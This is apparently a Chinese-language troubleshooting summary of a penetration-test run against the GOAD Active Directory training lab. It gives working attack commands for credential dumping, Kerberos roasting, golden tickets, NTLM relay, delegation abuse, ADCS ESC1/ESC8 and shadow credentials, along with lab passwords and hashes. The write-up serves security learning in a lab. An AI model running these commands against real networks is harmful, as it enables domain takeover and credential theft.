---
title: Summary Writeups
---



# GOAD 双森林靶场：问题排查与踩坑总结

> 本文从 `main.md`（GOAD 双森林完整打靶记录）中提炼出**所有遇到问题、异常和中断的点**，按攻击链顺序组织，每条给出：现象 → 原因 → 处理方式 → 原记录位置。

---

## 0. 环境速查

| 主机         | IP            | 域                        | 角色                         | SMB signing | Null Auth |
| ------------ | ------------- | ------------------------- | ---------------------------- | ----------- | --------- |
| KINGSLANDING | 192.168.56.10 | sevenkingdoms.local       | 根域 DC                      | True        | True      |
| WINTERFELL   | 192.168.56.11 | north.sevenkingdoms.local | 子域 DC                      | True        | True      |
| CASTELBLACK  | 192.168.56.22 | north.sevenkingdoms.local | 成员服务器（SQL）            | **False**   | -         |
| MEEREEN      | 192.168.56.12 | essos.local               | 根域 DC                      | True        | True      |
| BRAAVOS      | 192.168.56.23 | essos.local               | 成员服务器（SQL + ADCS Web） | **False**   | -         |
| overflow     | 192.168.56.1  | -                         | 攻击机 vboxnet0              | -           | -         |

主机与 signing 状态的原始枚举：

![](images/2026-10-03-14-09-59-image.png)

**问题 0-1：DNS 解析不完整，Kerberos / BloodHound 全流程依赖 hosts 文件**

- 现象：工具只用 IP 能连通，一旦走 Kerberos 或 BloodHound 采集就报域名解析失败。
- 原因：`-ns` 参数只作用于工具自身的 Kerberos/LDAP 通信，**不会改系统 DNS**；且 Kerberos 认域名不认 IP（票据里全是域名，要解析到 KDC）。
- 处理：用 `nxc smb` 生成 hosts 文件并追加进 `/etc/hosts`。

```bash
nxc smb 192.168.56.0/24 --generate-hosts-file hosts
```

![](images/2026-10-05-22-08-57-image.png)

---

## 1. 初始信息收集阶段的三个"不成功"

### 1.1 匿名读密码策略成功，但空会话枚举用户只在部分机器成功

- 现象：`nxc smb 192.168.56.0/24 -u '' -p '' --users` 中，**CASTELBLACK / BRAAVOS 返回 `STATUS_ACCESS_DENIED`**，只有三台 DC（MEEREEN / KINGSLANDING / WINTERFELL）能列出用户。
- 原因：成员服务器的匿名 SAMR 查询默认被拒；DC 上则因为 `Null Auth: True` 可匿名读取。
- 收获：在 WINTERFELL 上直接读到 `samwell.tarly (Password : Heartsbane)`——靶场故意留的明文密码提示。

![](images/2026-10-03-14-42-55-image.png)

顺带确认了密码策略是从匿名会话读出来的（说明该 DC 允许匿名读取 LSA 密码策略）：

![](images/2026-10-05-22-16-44-image.png)

### 1.2 RID 爆破：匿名失败，guest 也不行，只有带凭据才行

这是本阶段连续踩的三个坑：

| 尝试            | 命令                                                                   | 结果                              |
| --------------- | ---------------------------------------------------------------------- | --------------------------------- |
| 匿名 RID 爆破   | `nxc smb 192.168.56.11 -u '' -p '' --rid-brute`                        | `STATUS_ACCESS_DENIED`            |
| guest RID 爆破  | `nxc smb 192.168.56.11 -u 'guest' -p '' --rid-brute`                   | `STATUS_ACCOUNT_DISABLED`         |
| 域用户 RID 爆破 | `nxc smb 192.168.56.11 -u 'jeor.mormont' -p '_LOngCl@Ew_' --rid-brute` | **成功**，列出 500~1000+ 全域对象 |

![](images/2026-10-03-17-32-20-image.png)

![](images/2026-10-03-17-34-27-image.png)

![](images/2026-10-03-17-36-08-image.png)

- 结论：`Null Auth: True` 只代表"能建立空会话"，**不等于 LSARPC 的 RID 枚举被放行**。guest 账户在靶场里是禁用的，必须换有效凭据。

### 1.3 `--loggedon-users` 报 access denied，改用 `--reg-sessions`

- 现象：用 `jeor.mormont` 查在线用户，`--loggedon-users` 报 `rpc_s_access_denied`。
- 原因：`NetWkstaUserEnum` 需要管理员权限。
- 处理：换成 `--reg-sessions`（远程注册表 HKU 枚举），权限要求低，能拿到 SID，但结果是"间接推断"。

```bash
nxc smb 192.168.56.11 -u 'jeor.mormont' -p '_LOngCl@Ew_' --reg-sessions
```

![](images/2026-10-03-17-22-12-Screenshot_20261003_172104.png)

- 得到的 SID `...-1113` 需要再反查用户名，且可能有遗漏/误报。**一个查不出就换另一个接口**。

### 1.4 BloodHound 采集：跨域数据不全 + 域名解析报错

- 现象：`bloodhound-ce-python` 采集时报错退出。
- 原因：不加 `-gc` 时，跨域对象（跨域组成员、跨域引用）解析不全；`-ns` 不改系统 DNS，`winterfell.north.sevenkingdoms.local` 必须已在 `/etc/hosts` 里。
- 处理：`-ns 192.168.56.11` + hosts 文件 + 需要跨域完整数据时补 GC（本环境 GC 在 KINGSLANDING）。

---

## 2. 凭据复用与横向

### 2.1 同一凭据在不同域结果不同（不是所有机器都能登）

```bash
nxc smb 192.168.56.0/24 -u 'samwell.tarly' -p 'Heartsbane'
```

| 目标              | 结果                                    |
| ----------------- | --------------------------------------- |
| BRAAVOS (23)      | `[+] essos.local\samwell.tarly` (Guest) |
| MEEREEN (12)      | `STATUS_LOGON_FAILURE`                  |
| WINTERFELL (11)   | `[+] north.sevenkingdoms.local\...`     |
| KINGSLANDING (10) | `STATUS_LOGON_FAILURE`                  |
| CASTELBLACK (22)  | `[+] north.sevenkingdoms.local\...`     |

![](images/2026-10-03-16-10-54-image.png)

- 这只是"同名账户恰好密码相同"，不是跨域凭据共享；拿到凭据后要**整网段扫一遍**，看谁回 `Pwn3d!`。

### 2.2 `--lsa` 与 `-M lsassy` 不是一回事（容易混淆的点）

- `--lsa`：读注册表 `HKLM\SECURITY\Policy\Secrets`，拿服务账户密码、AutoLogon、机器账户密码、DPAPI 密钥。
- `-M lsassy`：dump LSASS 内存，拿当前/近期登录用户的明文、哈希、票据。

在 CASTELBLACK 上用 lsassy 拿到了 `NORTH\robb.stark` 和 `NORTH\sql_svc` 的 NTLM：

![](images/2026-10-03-18-45-07-image.png)

> 概念澄清：SMB 只负责把命令送过去、把结果带回来；真正 dump 的是目标机自己的 `comsvcs.dll` / `MiniDumpWriteDump`。

---

## 3. 黄金票据阶段

### 3.1 票据做出来了，但 "SID 不能错、用户名随便"

- 关键：`ticketer.py` 只负责"签一张票"，不管签的是谁。`-domain-sid` 决定签发域，`-extra-sid` 决定额外声称的身份（**必须带高权限 RID，如 519 = 根域 Enterprise Admins**），末尾的用户名只影响显示名。

![](images/2026-10-04-13-38-56-image.png)

### 3.2 `klist` 能看到票，但工具用不上 → 忘了 `KRB5CCNAME`

- 现象：票据生成成功，`klist` 默认看不到，或工具仍走 NTLM。
- 处理：`export KRB5CCNAME=Administrator.ccache`，之后所有调用底层 Kerberos 库的工具都会自动读。

![](images/2026-10-04-13-40-56-image.png)

### 3.3 `[Errno -3] Temporary failure in name resolution`（SEVENKINGDOMS.LOCAL:88）

- 现象：Kerberos 认证直接失败。
- 原因：**Kerberos 认域名不认 IP**，票据里全是域名，必须能解析出 KDC。
- 处理：把域名补进 `/etc/hosts`。这条和 0-1 是同一个根因，但在黄金票据阶段又踩了一次。

### 3.4 `lookupsid.py` / `secretsdump.py` 的 `@` 后面不能写 IP

- 现象：`@192.168.56.10` 报服务找不到。
- 原因：工具要用 `服务类型 + 域名` 构造 SPN（如 `cifs/kingslanding.sevenkingdoms.local`）去问 KDC，IP 拼不出合法 SPN。**NTLM 能用 IP，因为不走 KDC；Kerberos 不能。**
- 正确处理：

```bash
lookupsid.py -k -no-pass north.sevenkingdoms.local/administrator@kingslanding.sevenkingdoms.local 5000
```

- 口诀：`@` 后 = 要查的机器；`domain/` 前 = 你的认证身份（票据的 Realm）。

![](images/2026-10-11-09-30-54-image.png)

### 3.5 抓包分析中的两次困惑（用 Wireshark 定位）

**a. 跨域取 ST 到底走 AS 还是 TGS**

- 只要手上有票（正常登录或伪造），后续一切换票都走 **TGS，没有例外**。抓包印证：全程只有 TGS-REQ / TGS-REP，没有 AS-REQ。

![](images/2026-10-10-18-39-44-image.png)

![](images/2026-10-05-13-23-42-image.png)

**b. 跨域票据的 realm 与 sname 字段**

- `realm: NORTH.SEVENKINGDOMS.LOCAL`（签发域），但 `sname` 已经是 `cifs/KINGSLANDING.sevenkingdoms.local`（目标根域服务）——说明拿到的是 Inter-Realm TGT 换来的根域 ST。

![](images/2026-10-05-13-23-25-image.png)

![](images/2026-10-05-13-23-33-image.png)

- 跨域链路：客户端 → 子域 DC（用信任密钥发 Inter-Realm TGT）→ 根域 DC（解密、读 PAC、授权）→ 根域资源。

![](images/2026-10-05-19-38-23-image.png)

> 顺带一个"这是练习环境"的信号：`lookupsid.py -domain-sids ... @192.168.56.12` 用子域凭据去查根域可通，是因为信任关系让根域 LSA 只校验"会话有效性"，不做域归属检查。

---

## 4. 密码攻击阶段

### 4.1 AS-REP Roasting 和 Kerberoasting 的 hashcat 模式不能混

- 现象：`hashcat` 不破解，或直接报格式不对。
- 规则：**AS-REP = 18200，Kerberoast = 13100，普通 NTLM = 1000**。

```bash
GetNPUsers.py north.sevenkingdoms.local/ -usersfile goad_users.txt -no-pass -dc-ip 192.168.56.11 -outputfile hashcat.txt
hashcat -m 18200 ~/hashcat.txt ~/Desktop/rockyou.txt

GetUserSPNs.py north.sevenkingdoms.local/brandon.stark:iseedeadpeople -dc-ip 192.168.56.11 -outputfile north.ST.hash
hashcat -m 13100 north.ST.hash Desktop/rockyou.txt   # → jon.snow : iknownothing
```

![](images/2026-10-06-10-49-20-image.png)

### 4.2 账号=密码爆破只出一个结果 → 漏了 `--continue-on-success`

- 现象：一次只爆破到第一个有效凭证就停。
- 原因：工具默认设计如此。
- 处理：加 `--no-bruteforce --continue-on-success`。

```bash
nxc smb 192.168.56.11 -u goad_users.txt -p goad_users.txt --no-bruteforce --continue-on-success
```

---

## 5. 委派（约束委派）阶段

### 5.1 找到可利用的约束委派

![](images/2026-10-06-13-26-11-image.png)

![](images/2026-10-06-13-26-40-image.png)

`jon.snow`：`Constrained w/ Protocol Transition` → `CIFS/winterfell...`，这就是 S4U2Self + S4U2Proxy 的完整前提。

### 5.2 `-altservice` 不是"必须"的，只是伪装

- 现象：不理解为什么改了 SPN 还能认证成功。
- 原因：S4U2Proxy 的 ST **只认账号密钥**，`sname` 字段在加密保护范围之外，可被篡改；KDC 签票阶段只校验 `msDS-AllowedToDelegateTo` 里的主机名，目标服务实践上也大多不核对 sname 是不是自己。
- 结论：`-altservice` 主要用途是绕过 EDR 检测，**改不改都能通过认证**；能访问是因为 CIFS 和 LDAP 属于同一个 SPN 账户。

![](images/2026-10-06-14-35-22-image.png)

用 CIFS 的票去访问 LDAP，同样成功：

![](images/2026-10-09-14-55-50-image.png)

![](images/2026-10-09-14-57-51-image.png)

### 5.3 拿到 ST 后 MMC 认证成功，但 ccache 环境变量要重设

![](images/2026-10-06-13-52-49-image.png)

![](images/2026-10-06-13-39-01-image.png)

---

## 6. Responder 投毒与中继阶段

### 6.1 端口被 systemd-resolved 占用（53 端口冲突）

- 现象：Responder 起不来 / 收不到包。
- 原因：Responder 需要监听 53 端口，宿主机的 `systemd-resolved` 已占用。
- 处理：`mask` 掉，注意 **mask 后重启也起不来**，要手动 `unmask` 恢复。

```bash
sudo systemctl mask systemd-resolved systemd-resolved-varlink.socket systemd-resolved-monitor.socket
systemctl list-units --all | grep resolved
sudo systemctl stop 'systemd-resolved*'
```

![](images/2026-10-06-21-07-22-image.png)

### 6.2 抓到 hash 了，但防火墙拦着收不到数据

- 现象：Responder 屏幕没有 NTLMv2 输出。
- 原因：本机 ufw 拦截。
- 处理：`sudo ufw disable`。这是原文明确标注的坑。

![](images/2026-10-06-21-29-26-image.png)

### 6.3 `sudo` 环境下 PATH 不同，工具找不到

- 现象：`sudo ntlmrelayx.py` 报 command not found，普通用户下正常。
- 原因：sudo 提权后执行命令用的 `PATH` 与当前 shell 是两套。
- 处理：`sudo visudo` 改 secure_path。

### 6.4 Coercion + Relay：认证收到了，但 RBCD 没打下去

**a. `coerce_plus` 强制认证成功**

```bash
nxc smb 192.168.56.11 -u jon.snow -p iknownothing -M coerce_plus -o LISTENER=192.168.56.1
```

![](images/2026-10-07-10-44-49-image.png)

![](images/2026-10-07-11-03-17-image.png)

**b. MAQ 检查必须走 LDAP，SMB 看不了**

```bash
nxc ldap 192.168.56.11 -u jon.snow -p iknownothing -M maq
```

![](images/2026-10-07-11-39-06-image.png)

**c. 创建机器账户（能创建 ≠ 能打 RBCD）**

```bash
nxc smb 192.168.56.11 -u jon.snow -p iknownothing -M add-computer -o NAME=FAKE$ PASSWORD=Password123!
```

![](images/2026-10-07-11-44-17-image.png)

- 卡点：`WINTERFELL$` 没有配置错，`jon.snow` 对它没有写权限，**RBCD 这条链到这里走不通，原文直接放弃转别的路径**。这是本靶场一个明确的"死路记录"。

### 6.5 SOCKS 复用会话：nxc 用不了，Impacket 能用

| 工具                              | 结果          | 原因                                                                                                            |
| --------------------------------- | ------------- | --------------------------------------------------------------------------------------------------------------- |
| `nxc`                             | 走 SOCKS 失败 | 强制要求域名是 FQDN（`north.sevenkingdoms.local`），SOCKS 列表里是 `NORTH`；且 **nxc 不复用 SOCKS5 已认证会话** |
| `lookupsid.py` / `secretsdump.py` | 可直通        | Impacket 无 FQDN 强制校验，直接复用会话信息                                                                     |

```bash
sudo ntlmrelayx.py -tf relay.txt -of ntlm -smb2support -socks
proxychains lookupsid.py -no-pass NORTH/EDDARD.STARK@192.168.56.23 5000
```

![](images/2026-10-07-19-40-23-image.png)

![](images/2026-10-07-19-43-53-image.png)

![](images/2026-10-07-21-21-12-image.png)

### 6.6 多 RPC 调用的工具走 SOCKS 会中途断

- 现象：`lookupsid.py` 枚举到第 5 个用户就 `Error while reading from remote`。
- 原因：SOCKS 里的会话是**一次性**的，用完即断；每枚举一个用户就是一次 RPC 调用。
- 结论：**需要多次 RPC 的工具（lookupsid / samrdump）走 SOCKS 撑不住**，只有只建一次连接的工具（secretsdump）能跑完。

![](images/2026-10-07-21-18-40-image.png)

### 6.7 本地 445 → SOCKS 回环抓包显示 anonymous / ACCESS_DENIED

- 这是 `proxychains` 把流量送到 `127.0.0.1:1080` 后，本地回环链路上的探测包（`NTLMSSP_AUTH, User: anonymous` → `STATUS_ACCESS_DENIED`），**不是目标拒绝了你**，真实会话在 SOCKS 缓存里。

![](images/2026-10-07-20-43-18-image.png)

---

## 7. IPv6 投毒 + RBCD 阶段

### 7.1 WPAD 链路上 `-wh` 到底该不该加

原文明确写了一整段辨析，这是很容易搞混的点：

| 触发方式                                       | 是否需要 `-wh`                                            |
| ---------------------------------------------- | --------------------------------------------------------- |
| mitm6 / Responder 的 WPAD 欺骗                 | **必须加**（要生成 PAC 告诉受害者用我当代理）             |
| PetitPotam / printerbug / WebDAV / 纯 SMB 中继 | 不需要，`ntlmrelayx` 的 HTTP 服务本来就走 401 → NTLM 挑战 |

### 7.2 两条 relay 会话导致 `--delegate-access` 没写进 RBCD

- 现象：日志里出现 `[1]` 和 `[2]` 两条从 `BRAAVOS$` 到 `ldaps://meereen.essos.local` 的会话，工具对第二条报 `Delegate attack already performed for this computer, skipping`，**RBCD 属性没写成功**；而机器账户 `relayuser$` 已经创建好了。
- 处理：手动把 `relayuser$` 的 SID 写进 `BRAAVOS$` 的 `msDS-AllowedToActOnBehalfOfOtherIdentity`。

![](images/2026-10-08-15-54-24-image.png)

![](images/2026-10-08-16-00-02-image.png)

![](images/2026-10-08-16-15-28-image.png)

- 原理补充：能写的前提是**被中继的账户对目标计算机账户有写权限**——这里是 `BRAAVOS$` 自己发起的认证，计算机账户默认对自己有写权限。

### 7.3 `getST.py` 报 "does not have constrained delegation permissions"

```
[-] Probably user relayuser$ does not have constrained delegation permisions or impersonated user does not exist
```

- 原因：`-spn` 写了目标上不存在的服务，找不到服务就退化成这个报错。
- 处理：先用 `setspn -L BRAAVOS$` 确认存在的 SPN，再填 `HOST/braavos.essos.local`。

![](images/2026-10-08-19-16-50-image.png)

![](images/2026-10-08-19-20-02-image.png)

- 注意：RBCD 和传统约束委派的检查点不同——RBCD 只看**资源方**的 `msDS-AllowedToActOnBehalfOfOtherIdentity`，不需要检查 `msDS-AllowedToDelegateTo` 或 `TrustedToAuthForDelegation`。

### 7.4 拿到的是 BRAAVOS 本地 Administrator，不能用来跑 BloodHound

- 现象：登录成功，`whoami /user` 显示 `braavos\administrator` 的 SID 是 `S-1-5-21-891146837-3439257491-1466531097-500`——**这是本机 SAM 里的本地账户，不是 essos 域账户**。
- 后果：用它跑 BloodHound 会得到错误的域上下文，改用域账户 `sql_svc`。

![](images/2026-10-08-19-51-39-image.png)

![](images/2026-10-08-19-17-42-image.png)

### 7.5 命令抄错了：dump LSA 写成了 `--sam`

- 原文"先 dump 一下 lsa"下面贴的却是 `nxc smb 192.168.56.23 -k --use-kcache --sam`（应为 `--lsa`）。实际输出里包含 `dpapi_machinekey` / `dpapi_userkey`：

![](images/2026-10-08-20-02-46-image.png)

> `dpapi_machinekey` / `dpapi_userkey` 是 DPAPI 主密钥，能解开浏览器保存的密码、RDP 凭据、Wi-Fi 密码等。

### 7.6 `sql_svc` 不在 Domain Admins（预期外的"失败"）

- 传了 BloodHound 却发现 `sql_svc` 只属于 Domain Users，于是这条链终止，转到中继 + ADCS。

![](images/2026-10-08-20-21-41-image.png)

![](images/2026-10-08-20-25-24-image.png)

---

## 8. ADCS（ESC1 / ESC8）阶段

### 8.1 证书服务在哪台机器上：Service Name ≠ CA Name

- `CertSvc` 是 Windows 服务名（`Get-Service CertSvc`）；`ESSOS-CA` / `SEVENKINGDOMS-CA` 是 **CA 在 AD 里的对象名**。

![](images/2026-10-07-13-25-59-image.png)

![](images/2026-10-07-13-30-19-image.png)

### 8.2 `certipy req` 报 `Failed to connect to endpoint ncacn_np:...[\pipe\cert]`

- 现象：用 `-dc-ip 192.168.56.12`（MEEREEN）申请证书，管道连不上。
- 原因：**CA 不在域控上，在成员服务器 BRAAVOS 上**，`\pipe\cert` 只在装 CA 的机器上。
- 处理：先用 `nxc ldap -M adcs` 查出 CA 主机，再把 `-dc-ip` 指向 CA 所在 IP。

![](images/2026-10-11-13-51-00-image.png)

![](images/2026-10-11-13-58-46-image.png)

```bash
nxc ldap 192.168.56.12 -u 'sql_svc' -p 'YouWillNotKerboroast1ngMeeeeee' -M adcs
certipy req -u 'sql_svc' -p 'YouWillNotKerboroast1ngMeeeeee' -dc-ip 192.168.56.23 -ca 'ESSOS-CA' -template 'ESC1' -upn 'administrator@essos.local' -out esc1_admin
```

- **`-dc-ip` 是"万能目标参数"，填什么取决于子命令**：`find` 填域控（查 LDAP），`req` 填 CA 主机（连证书服务），`auth` 通常填域控（PKINIT 要连 KDC，但 certipy 会自动纠正）。

### 8.3 ESC1 的条件怎么快速确认

```bash
grep -A 40 'Template Name.* ESC1' ADCS_Certipy.txt
```

两个必备条件：`Enrollee Supplies Subject: True` + 模板允许 Client Authentication。

![](images/2026-10-11-13-30-11-image.png)

![](images/2026-10-11-13-41-53-image.png)

### 8.4 `KDC_ERR_PADATA_TYPE_NOSUPP`：PKINIT 失败

- 现象：证书拿到，`certipy auth` 报 `PADATA_TYPE_NOSUPP`。
- 原因：**那台 DC 自己没有 KDC 证书**（PKINIT 需要 KDC 证书才能验证证书预认证）。
- 处理：
  1. `certutil -dcinfo` 检查 DC 上有没有 KDC 证书（模板通常是 `KerberosAuthentication` 或旧的 `DomainController`）；
  2. 本环境重启所有靶机后又能通了 → 说明不是 PKINIT 被禁用，而是**服务没加载好**。

![](images/2026-10-11-14-15-31-image.png)

![](images/2026-10-11-14-43-55-image.png)

![](images/2026-10-11-19-14-44-image.png)

- 两个不同的错误要分清：`KDC_ERR_CLIENT_NAME_MISMATCH (0x24)` = 强映射拒绝；`KDC_ERR_PADATA_TYPE_NOSUPP` = PKINIT 本身不支持。

### 8.5 PKINIT 不通时的替代路径：LDAPS + Schannel

- 域控 636 端口支持 Schannel（微软的 TLS 实现），可在 TLS 握手阶段直接交客户端证书做双向认证。

```bash
certipy auth -pfx 'esc1_admin.pfx' -dc-ip 192.168.56.12 -ldap-shell
```

![](images/2026-10-11-14-58-04-image.png)

### 8.6 LAPS 读到了密码，但登录失败

- 现象：`get_laps_password BRAAVOS$` 得到 `bC{(0)/m#YC]!4`，`--local-auth` 登录 `STATUS_LOGON_FAILURE`。
- 原因：**读到了过期的 LAPS 密码**（LAPS 会定期轮换，存的是上一次的值）。
- 处理：不纠结，直接在 ldap-shell 里新建用户并写进 Domain Admins。

![](images/2026-10-11-15-16-00-image.png)

![](images/2026-10-11-15-21-42-image.png)

![](images/2026-10-11-15-27-23-image.png)

![](images/2026-10-11-15-28-31-image.png)

![](images/2026-10-11-15-30-21-image.png)

![](images/2026-10-11-15-32-26-image.png)

### 8.7 Domain Admin 也不一定能"爆破"出东西

- 现象：`hacker`（Domain Admin）对 `192.168.56.23 --rid-brute`，列出来的全是 BRAAVOS 本地账户，看不到 `hacker` 自己。
- 原因：RID 爆破查的是目标机器的 SAM；`hacker` 是 essos 域账号，存放在 DC 的 NTDS 里，不在 23 这台机器上。

![](images/2026-10-11-16-08-16-image.png)

![](images/2026-10-11-16-11-29-image.png)

### 8.8 ESC8：中继到 /certsrv 拿到 DC 机器证书 → NTDS 被拒 → 成功

- 目标 URL：`http://<host>/certsrv/certfnsh.asp`（ADCS Web 注册接口，默认路径）。

```bash
sudo certipy relay -target http://192.168.56.23/certsrv/certfnsh.asp -template DomainController
certipy auth -pfx 'meereen.pfx' -dc-ip 192.168.56.12
```

![](images/2026-10-11-19-43-10-image.png)

![](images/2026-10-11-19-46-47-image.png)

**关键点：`certipy auth` 为什么能直接吐 NT hash**

1. PKINIT 认证成功后，KDC 会把账户的 NTLM 哈希封进 TGT 的 `PAC_CREDENTIAL_INFO`（微软为回退 NTLM 做的设计）。
2. 用一个 U2U 请求向 KDC 申请"访问自己"的 ST，因为目标是自己，密钥自己就有，直接解密掏出哈希。

**脚本跑 `--ntds` 时的两段输出**

```
[-] RemoteOperations failed: DCERPC Runtime Error: code: 0x5 - rpc_s_access_denied
[+] Dumping the NTDS, this could take a while ...
```

![](images/2026-10-11-19-58-01-image.png)

- 先报 denied 再成功，是**正常的**：前面那步是普通 RPC 探测（机器账户权限很低，连 RPC 都被拒），后面走的是 **DCSync（DRSUAPI）**。之所以能 DCSync，是因为**所有域控的机器账户**都被授予了 `Replicating Directory Changes` / `Replicating Directory Changes All`。

---

## 9. 跨林：外部组 / 外部用户

### 9.1 外部用户是"权限占位符"（foreignSecurityPrincipal）

- 现象：根域 `sevenkingdoms.local` 里出现一个 `daenerys.targaryen`，`Distinguished Name` 和 `Domain FQDN` 却是 `ESSOS.LOCAL`。
- 原因：跨域加组时，本域不能存外部用户对象，只能存一个 FSP（只含 SID 的引用指针）。

![](images/2026-10-11-20-48-09-image.png)

![](images/2026-10-11-20-51-09-image.png)

![](images/2026-10-11-20-52-38-image.png)

### 9.2 跨域用户 NTLM 认证必须 `-d` 指定所属域

```
nxc ldap 192.168.56.10 -u 'daenerys.targaryen' -H '3453...'          → STATUS_LOGON_FAILURE
nxc ldap 192.168.56.10 -u 'daenerys.targaryen' -H '3453...' -d essos.local → 成功
```

- 链路：NTLM 请求带 `domain=ESSOS` → SEVENKINGDOMS 通过信任转发给 ESSOS DC 验证 → 回传结果放行。

![](images/2026-10-11-21-45-00-image.png)

![](images/2026-10-12-17-58-39-image.png)

### 9.3 影子凭证打下 KINGSLANDING$（根域 DC 计算机账户）

- 前提：外部组对 `KINGSLANDING$` 有 `GenericAll`。

![](images/2026-10-11-21-25-59-image.png)

```bash
certipy shadow auto -u 'daenerys.targaryen@essos.local' -hashes :34534854d33b398b66684072224bb47a \
  -account 'KINGSLANDING$' -dc-ip 192.168.56.10 -dc-host 'KINGSLANDING.SEVENKINGDOMS.LOCAL'
```

![](images/2026-10-11-22-16-18-image.png)

原理：谁拥有 `msDS-KeyCredentialLink` 里公钥对应的私钥，谁就是这个对象——**KDC 处理 PKINIT 时只比对 AS-REQ 里的公钥和该属性，不验证 CA 签名**。之后 U2U 请求 → UnPAC-the-hash → DCSync。

---

## 10. 跨林：嵌套组与 ACL 滥用

### 10.1 GenericWrite 和 WriteDacl 的区别（容易被绕晕）

| 权限           | 作用对象          | 能干什么                       |
| -------------- | ----------------- | ------------------------------ |
| `GenericWrite` | 组对象的**属性**  | 改 `member`，直接把自己加进组  |
| `WriteDacl`    | 组对象的 **DACL** | 重新定义"谁对这个组有什么权限" |

![](images/2026-10-12-11-57-21-image.png)

![](images/2026-10-12-11-56-56-image.png)

### 10.2 机器账户做 AS-REP Roasting 没有意义

- 现象：想着关掉 `JORAH.MORMONT` 的预认证属性做 AS-REP，但对机器账户不适用。
- 原因：机器账户密码由客户端随机生成，约 120 字符，**每 30 天自动轮换**，对用户和管理员都不可见——破解概率极低。
- 处理：改走影子凭证。

### 10.3 影子凭证：`certipy auth` 必须给 `-username` 和 `-domain`

- 现象：

```
[!] Could not find identity in the provided certificate
[!] Username or domain is not specified, and identity information was not found in the certificate
```

- 原因：影子凭证生成的证书里**没有 SAN/UPN 身份信息**（是纯密钥凭证），必须手动指定主体。

```bash
certipy auth -pfx 'TYRON.LANNISTER_....pfx' -username 'TYRON.LANNISTER' -domain 'sevenkingdoms.local' -dc-ip 192.168.56.10
```

![](images/2026-10-12-13-14-50-image.png)

![](images/2026-10-12-13-15-39-image.png)

### 10.4 nxc `shadow-creds` 模块要带 `-d`

- 对 BRAAVOS$ 注入密钥时，用了 `sevenkingdoms.local` 的凭据去连 `192.168.56.12`（essos 的 DC），必须显式 `-d 'sevenkingdoms.local'`，否则认证失败。

```bash
nxc ldap 192.168.56.12 -u 'tyron.lannister' -H 'b3b3717f7d51b37fb325f7e7d048e998' -d 'sevenkingdoms.local' -M shadow-creds -o TARGET=braavos$ ACTION=add
```

![](images/2026-10-12-19-02-27-image.png)

### 10.5 宿主机 Wireshark 抓不到 DC 之间的流量

- 现象：想确认跨域信任认证过程，宿主机抓包只能看到 `192.168.56.1` 与单台 VM 之间的包。
- 原因：**VirtualBox 的 vboxnet0 内部是交换机语义，每个端口对应一个 MAC**，宿主机网卡只是交换机上的一个普通端口，VM 之间的东西向流量根本不过宿主机网卡。
- 处理：在 `.10` 或 `.12` 这两台 VM 内部跑 Wireshark。

![](images/2026-10-12-18-26-07-image.png)

![](images/2026-10-12-18-18-48-image.png)

![](images/2026-10-12-18-20-22-image.png)

---

## 11. 坑点速查表

| #   | 现象                                    | 根因                                            | 一句话修复                                        |
| --- | --------------------------------------- | ----------------------------------------------- | ------------------------------------------------- |
| 1   | Kerberos 报 name resolution             | 工具 `-ns` 不改系统 DNS；Kerberos 认域名不认 IP | 把域名写进 `/etc/hosts`                           |
| 2   | 匿名/guest RID 爆破被拒                 | Null Auth ≠ LSARPC 放行；guest 被禁用           | 换有效域凭据                                      |
| 3   | `--loggedon-users` access denied        | 需要管理员                                      | 换 `--reg-sessions`                               |
| 4   | BloodHound 跨域数据不全                 | 没指定 GC                                       | `-gc kingslanding`                                |
| 5   | 票据生成但工具不用                      | 没设 `KRB5CCNAME`                               | `export KRB5CCNAME=xxx.ccache`                    |
| 6   | `@IP` 报服务找不到                      | SPN 只能用 FQDN 构造                            | `@kingslanding.sevenkingdoms.local`               |
| 7   | hashcat 不破解                          | 模式选错                                        | AS-REP 18200 / Kerberoast 13100 / NTLM 1000       |
| 8   | 账号=密码只出一个                       | 工具默认停在首个成功                            | `--continue-on-success`                           |
| 9   | Responder 起不来                        | 53 端口被 systemd-resolved 占用                 | `systemctl mask`（记得 unmask）                   |
| 10  | Responder 收不到 hash                   | ufw 拦截                                        | `sudo ufw disable`                                |
| 11  | `sudo ntlmrelayx.py` 找不到命令         | sudo 的 PATH 与 shell 不同                      | `visudo` 改 secure_path                           |
| 12  | RBCD 没写成功                           | 出现两条 relay 会话，第二条被 skip              | 手动写 `msDS-AllowedToActOnBehalfOfOtherIdentity` |
| 13  | `getST.py` 报无委派权限                 | `-spn` 写了不存在的服务                         | `setspn -L <host>$` 先确认                        |
| 14  | 拿到的 Administrator 跑 BloodHound 不对 | 那是成员服务器的**本地** Administrator          | 换域账户                                          |
| 15  | `lookupsid` 走 SOCKS 中途断             | SOCKS 会话一次性，多 RPC 撑不住                 | 改用 secretsdump，或不用代理                      |
| 16  | nxc 走 SOCKS 失败                       | nxc 要求 FQDN 且不复用 SOCKS 会话               | 换 Impacket 原生工具                              |
| 17  | `certipy req` 报 `\pipe\cert` 连不上    | CA 不在 DC 上                                   | `-dc-ip` 指向 CA 主机                             |
| 18  | `KDC_ERR_PADATA_TYPE_NOSUPP`            | DC 缺 KDC 证书 / 服务未加载                     | `certutil -dcinfo` 检查；重启后复测               |
| 19  | LAPS 密码登录失败                       | 读到的是过期密码                                | 走 ldap-shell 自建 DA 用户                        |
| 20  | DA 帐号 RID 爆破看不到自己              | RID 爆破查的是目标机 SAM                        | 属正常，域账户在 NTDS                             |
| 21  | `--ntds` 先报 access denied 后成功      | 前面是普通 RPC，后面是 DCSync                   | 正常现象，不用管                                  |
| 22  | 跨域用户认证 `LOGON_FAILURE`            | 没指定所属域                                    | 加 `-d essos.local`                               |
| 23  | 影子凭证 `certipy auth` 找不到身份      | 证书里没有 SAN/UPN                              | 手动 `-username` + `-domain`                      |
| 24  | 宿主机抓不到 DC↔DC 流量                 | vboxnet0 是交换机语义                           | 在 VM 内抓包                                      |

---

## 12. 附：原文档中需要修正的两处笔误

1. 7.5 节：dump LSA 的命令写成了 `--sam`，应为 `--lsa`。
2. 黄金票据一节 `ticketer.py` 命令里，`-extra-sid` 的 SID 和"用户名"占位符混排在同一行，实际执行时要分开传参（`-user-id` / `-groups` 也有对应选项）。

![](images/2026-10-11-11-10-00-image.png)
